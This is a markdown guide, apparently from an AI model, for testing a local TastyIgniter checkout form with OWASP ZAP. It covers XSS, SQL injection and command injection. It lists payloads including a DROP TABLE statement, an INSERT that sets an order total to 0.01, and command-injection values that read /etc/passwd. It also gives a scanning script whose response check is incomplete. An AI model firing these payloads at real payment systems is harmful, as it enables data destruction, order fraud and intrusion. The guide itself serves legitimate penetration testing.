# Focused Payment Form Security Testing
## Test Only: Injection & XSS on Special Instructions

### 🎯 **Specific Test Focus:**
1. **XSS on Special Instructions field**
2. **SQL Injection in payment form inputs**
3. **Command Injection in payment forms**

---

## **Method 1: ZAP Automated Scan (Focused)**

### Configure ZAP for Payment-Only Testing:

1. **In ZAP, go to Tools → Policy Manager**
2. **Create New Policy**: "Payment Form Security Only"
3. **Enable ONLY these scanners**:
   - ✅ **Cross Site Scripting (Reflected)** - For special instructions
   - ✅ **SQL Injection** - For payment form inputs
   - ✅ **Command Injection** - For payment form inputs
   - ❌ Disable all other scanners

4. **Set Attack Strength**: **High**
5. **Set Alert Threshold**: **Medium**

### Start Focused Scan:
1. **Click "Automated Scan"**
2. **Enter URL**: `http://localhost:8000`
3. **Click "Attack"**

---

## **Method 2: Manual Testing (Quick & Direct)**

### **Step 1: Navigate to Payment Forms**
1. Open browser with ZAP proxy (127.0.0.1:8080)
2. Go to: `http://localhost:8000`
3. Login and proceed to checkout
4. Find payment form with "Special Instructions" field

### **Step 2: Test XSS in Special Instructions**

**Test these payloads in the "Special Instructions" field:**

```html
<!-- Basic XSS -->
<script>alert('XSS')</script>
<img src=x onerror=alert('XSS')>
javascript:alert('XSS')

<!-- Advanced XSS -->
<body onload=alert('XSS')>
<input onfocus=alert('XSS') autofocus>
<svg onload=alert('XSS')>
<iframe src=javascript:alert('XSS')></iframe>
```

**Expected Result**: If vulnerable, script executes in browser

### **Step 3: Test SQL Injection in Payment Forms**

**Test these payloads in payment form fields:**

```sql
<!-- Basic SQL Injection -->
' OR '1'='1
'; DROP TABLE orders; --
' UNION SELECT * FROM users --

<!-- Advanced SQL Injection -->
1'; INSERT INTO orders (customer_id, total) VALUES (1, 0.01); --
admin' OR '1'='1'--
' OR '1'='1' LIMIT 1 --
```

**Expected Result**: If vulnerable, may see database error messages

### **Step 4: Test Command Injection**

**Test these payloads in payment form fields:**

```bash
<!-- Basic Command Injection -->
; cat /etc/passwd
| whoami
& dir
`id`

<!-- Advanced Command Injection -->
; ls -la
| type C:\Windows\System32\drivers\etc\hosts
$(whoami)
```

**Expected Result**: If vulnerable, may see system file contents or command output

---

## **Method 3: Targeted ZAP Script**

### Create Focused Test Script:

```javascript
// Focused Payment Form Testing Script
var PaymentFormTest = {
    
    // Test XSS in special instructions
    testSpecialInstructionsXSS: function() {
        var xssPayloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<body onload=alert('XSS')>",
            "<input onfocus=alert('XSS') autofocus>"
        ];
        
        for (var i = 0; i < xssPayloads.length; i++) {
            this.sendPaymentRequest({
                "special_instructions": xssPayloads[i],
                "order_comment": xssPayloads[i],
                "delivery_comment": xssPayloads[i]
            });
        }
    },
    
    // Test SQL injection in payment forms
    testPaymentSQLInjection: function() {
        var sqlPayloads = [
            "' OR '1'='1",
            "'; DROP TABLE orders; --",
            "' UNION SELECT * FROM users --",
            "1'; INSERT INTO orders (customer_id, total) VALUES (1, 0.01); --"
        ];
        
        for (var i = 0; i < sqlPayloads.length; i++) {
            this.sendPaymentRequest({
                "order_id": sqlPayloads[i],
                "customer_id": sqlPayloads[i],
                "payment_amount": sqlPayloads[i]
            });
        }
    },
    
    // Test command injection in payment forms
    testPaymentCommandInjection: function() {
        var cmdPayloads = [
            "; cat /etc/passwd",
            "| whoami",
            "& dir",
            "`id`"
        ];
        
        for (var i = 0; i < cmdPayloads.length; i++) {
            this.sendPaymentRequest({
                "order_notes": cmdPayloads[i],
                "delivery_instructions": cmdPayloads[i],
                "special_instructions": cmdPayloads[i]
            });
        }
    },
    
    // Send payment request
    sendPaymentRequest: function(data) {
        var request = {
            "url": "http://localhost:8000/checkout",
            "method": "POST",
            "data": data
        };
        
        // Send request and analyze response
        this.analyzeResponse(request);
    },
    
    // Analyze response for vulnerabilities
    analyzeResponse: function(request) {
        // Check for XSS indicators
        if (request.response.includes("<script>") || request.response.includes("alert(")) {
            print("XSS vulnerability found in: " + request.url);
        }
        
        // Check for SQL error indicators
        if (request.response.includes("SQL") || request.response.includes("database") || 
            request.response.includes("mysql") || request.response.includes("error")) {
            print("SQL injection vulnerability found in: " + request.url);
        }
        
        // Check for command injection indicators
        if (request.response.includes("root:") || request.response.includes("passwd") || 
            request.response.includes("uid=") || request.response.includes("whoami")) {
            print("Command injection vulnerability found in: " + request.url);
        }
    }
};

// Run focused tests
PaymentFormTest.testSpecialInstructionsXSS();
PaymentFormTest.testPaymentSQLInjection();
PaymentFormTest.testPaymentCommandInjection();
```

---

## **Quick Test Checklist**

### **XSS Testing (Special Instructions):**
- [ ] Navigate to checkout page
- [ ] Find "Special Instructions" field
- [ ] Enter: `<script>alert('XSS')</script>`
- [ ] Submit form
- [ ] Check if script executes

### **SQL Injection Testing (Payment Forms):**
- [ ] In any payment field, enter: `' OR '1'='1`
- [ ] Submit form
- [ ] Check for database error messages

### **Command Injection Testing (Payment Forms):**
- [ ] In order comments field, enter: `; cat /etc/passwd`
- [ ] Submit form
- [ ] Check for system file contents

---

## **Expected Results**

### **If Vulnerable:**
- **XSS**: Scripts execute in browser
- **SQL Injection**: Database error messages appear
- **Command Injection**: System files/commands execute

### **If Secure:**
- **XSS**: Scripts are escaped, not executed
- **SQL Injection**: No database errors
- **Command Injection**: Commands are not executed

---

## **Focus Areas for TastyIgniter:**

1. **Special Instructions field** - Primary XSS target
2. **Payment form inputs** - SQL injection risk
3. **Order comment fields** - Command injection risk

This focused approach tests only the specific vulnerabilities you mentioned: injection and XSS on special instructions in payment forms.
